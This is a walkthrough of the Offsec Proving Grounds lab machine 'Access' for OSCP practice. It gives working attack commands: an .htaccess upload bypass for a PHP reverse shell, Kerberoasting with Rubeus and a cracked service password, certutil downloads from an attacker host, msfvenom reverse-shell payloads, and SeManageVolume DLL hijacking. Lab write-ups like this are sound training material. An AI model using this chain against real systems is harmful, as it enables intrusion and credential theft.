---
layout: post
title: Access Offsec Proving Grounds
by: Raymond Truong
date: 2026-12-01 10:58 +1100
description: A walkthrough of Offsec Proving grounds machine Access
categories: [OSCP, Active Directory]
tags: [Active Directory, File Upload vulns]
---

## nmap scan

```bash
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7)
|_http-server-header: Apache/2.4.48 (Win64) OpenSSL/1.1.1k PHP/8.0.7
|_http-title: Access The Event
| http-methods: 
|   Supported Methods: GET POST OPTIONS HEAD TRACE
|_  Potentially risky methods: TRACE
|_http-favicon: Unknown favicon MD5: FED84E16B6CCFE88EE7FFAAE5DFEFD34
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-10-14 23:33:21Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: access.offsec, Site: Default-First-Site-Name)
443/tcp   open  ssl/http      Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7)
|_ssl-date: TLS randomness does not represent time
| http-methods: 
|   Supported Methods: GET POST OPTIONS HEAD TRACE
|_  Potentially risky methods: TRACE
| ssl-cert: Subject: commonName=localhost
| Issuer: commonName=localhost
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2009-11-10T23:48:47
| Not valid after:  2019-11-08T23:48:47
| MD5:     a0a4 4cc9 9e84 b26f 9e63 9f9e d229 dee0
| SHA-1:   b023 8c54 7a90 5bfa 119c 4e8b acca eacf 3649 1ff6
|_SHA-256: 0169 7338 0c0f 1df0 0bd9 593e d8d5 efa3 706c d6df 7993 f614 1272 b805 22ac dd23
|_http-server-header: Apache/2.4.48 (Win64) OpenSSL/1.1.1k PHP/8.0.7
| tls-alpn: 
|_  http/1.1
|_http-title: Access The Event
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: access.offsec, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49671/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  msrpc         Microsoft Windows RPC
49679/tcp open  msrpc         Microsoft Windows RPC
49701/tcp open  msrpc         Microsoft Windows RPC
49781/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: SERVER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-10-14T23:34:19
|_  start_date: N/A
|_clock-skew: -1s
```

This box shows quite a few open ports, I will begin by seeing if I can null authenticate to SMB and seeing what LDAP returns.

## SMB LDAP

```bash
smbclient -L //$IP/ -U anonymous
enum4linux -a $IP
```
![smb-client](assets/img/Access/access_smb_client.png)
![enum4linux](assets/img/Access/access_enum4linux.png)

```bash
ldapsearch -x -H ldap://$IP -s base namingContexts
```

![ldap](assets/img/Access/access_ldap.png)

This shows a Distinguished Name of access.offsec. I update my ldapsearch query to reflect the Distinguished Name in order to see if it will return anything interesting. 

```bash
ldapsearch -H ldap://$IP -x -b "DC=access,DC=offsec"
```

![ldap2](assets/img/Access/access_ldap2.png)

It doesn't return any useful information so I move to port 80.

## Port 80 http

### Initial curl

```bash
curl -i $URL
```

![curl](assets/img/Access/access_curl.png)
![webpage](assets/img/Access/access_webpage.png)

Clicking on the buy now button brings up a window where there is a button to upload files. 

![upload_button](assets/img/Access/access_upload_button.png)

Attempting to upload any files returns me to a page extension of Ticket.php. Files with the extension .php cannot be uploaded and I can view the uploads in the /uploads directory of the webserver. I attempt to upload a webshell with the extension .jpg but the code doesn't execute. 

![uploads](assets/img/Access/access_uploads.png)
![webshell.jpg](assets/img/Access/access_jpgwebshell.png)

## File upload via .htaccess

Eventually I try and upload a .htaccess file. The .htaccess file is a file used by Apache web servers which apply specific directives to a directory. One thing I may be able to do is have it interpret .xxx extension as .php. I will see if I can make it execute a .dork file as .php, this will navigate any filtering of the .php extension.

```bash
echo "AddType application/x-httpd-php .dork" >> htaccess
```

I save it as htaccess because I realise that I'm unable to view the file in a navigator on Linux if it's prepended with a '.' at the begginning. I will capture the request in Burp and add the '.' there.

![upload](assets/img/Access/access_upload.png)
![burp](assets/img/Access/access_burp.png)

In the above image, the '.' is added to the parameter "filename" before sending the request.

I create a reverse shell from [revshells](https://www.revshells.com/) with the file extension ".dork" and upload it. I await listening from my Netcat listener and get a reverse shell.

![revshells](assets/img/Access/access_revshells.png)
![upload2](assets/img/Access/access_upload2.png)

```bash
nc -lvnp 443
```

![netcat](assets/img/Access/access_netcat.png)

## As user svc_apache

I arrive as user svc_apache. I can see there is another user named svc_mssql which is clearly a service account. I should be able to kerberoast them and obtain the hash. for this I will use Rubeus.

I host a python server on my local offering rubeus.exe

```python
python3 -m http.server 80
```

```powershell
certutil -urlcache -f -split http://192.168.45.224/rubeus.exe
```

With it on the box I run this command
### Kerberoast
```powershell
.\\Rubeus.exe kerberoast /outfile:kerberoast.hashes
```

![rubeus](assets/img/Access/access_rubeus.png)

I trasnfer the hash to a file called hashes.txt. From here I will use john to get the hash.

```bash
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

The password is trustno1. Unfortunately I cannot login using evilwinrm on this machine. Instead I will use RunasCs.ps1 found [here](https://github.com/antonioCoco/RunasCs/blob/master/Invoke-RunasCs.ps1). RunasCS is an utility which can be run using as different users by using different user credentials.

I create an msfvenom payload and host it and Invoke-RunasCs.ps1 on a python webserver in order to upload them.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.168 LPORT=443 -f exe -o shell.exe
```
![msfvenom](assets/img/Access/access_msfvenom.png)
```bash
python3 -m http.server 80
```
### RunasCs
```powershell
certutil -urlcache -f -split http://192.168.45.224/Invoke-RunasCs.ps1
certutil -urlcache -f -split http://192.168.45.224/shell.exe
```

I import Invoke-RunasCs.ps1 and use the password with command whoami to see if it will return as user svc_mssql.

```powershell
import-module .\Invoke-RunasCs.ps1
Invoke-RunasCs -Username svc_mssql -Password trustno1 -Command "whoami"
```

![runas](assets/img/Access/access_runas.png)

With this I run the reverse shell and connect back as user svc_mssql at my awaiting netcat listener.

```powershell
Invoke-RunasCs -Username svc_mssql -Password trustno1 -Command ".\shell.exe"
```

```bash
nc -lvnp 443
```
## As user svc_mssql

As I'm a service account I should have particular privileges which should be interesting.

```powershell
whoami /priv
```

![privs](assets/img/Access/access_privs.png)

I was expecting SeImpersonate, instead there is the SeManageVolume privilege. which should allow me to write malicious .dll files anywhere. Once I do that I can restart a service which runs as nt authority/network service. A good resource for this can be found [here](https://github.com/xct/SeManageVolumeAbuse).

I download the executeable which enables me to write on the C drive and get it on the machine via a webserver.

### SeManageVolumeExploit

![sevolume](assets/img/Access/access_sevolume.png)

```powershell
.\SeManageVolumeExploit.exe
```
![sevolume](assets/img/Access/access_volumeexploit.png)

With this executed I should be able to write .dll files anywhere in the C drive. I will modify the tzres.dll file.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.168 LPORT=80 -f dll -o tzres.dll
```
### Exploit to nt authority/network service

![tzres](assets/img/Access/access_tzres.png)

I move it to the appropriate location and run systeminfo which will cause it to connect back to my awaiting netcat listener as nt authority\network service.

```powershell
systeminfo
```

```bash
nc -lvnp 80
```

![systeminfo](assets/img/Access/access_systeminfo.png)
![ntauthority](assets/img/Access/access_ntauthority.png)